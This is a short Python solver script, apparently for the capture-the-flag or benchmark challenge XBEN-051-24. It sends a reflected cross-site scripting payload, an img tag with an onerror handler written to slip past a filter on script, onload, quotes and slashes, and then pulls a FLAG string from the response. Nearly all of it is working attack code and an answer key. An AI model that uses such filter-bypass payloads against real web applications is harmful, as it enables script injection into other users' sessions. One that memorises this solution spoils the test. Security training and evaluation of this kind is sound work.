#!/usr/bin/env python3
# XBEN-051-24: img onerror with double quotes (no script, onload, ', /)
import re, sys, urllib.parse, urllib.request

base = sys.argv[1].rstrip('/')
payload = '<img src=x onerror=alert("XSS")>'
data = urllib.parse.urlencode({'name': payload})
if 'GET' == 'GET':
    req = urllib.request.Request(base + '/page?' + data)
else:
    req = urllib.request.Request(base + '/page', data=data.encode())
body = urllib.request.urlopen(req, timeout=60).read().decode('utf-8', 'replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if not m:
    print('no flag'); print(body[-800:]); sys.exit(1)
print(m.group(0))
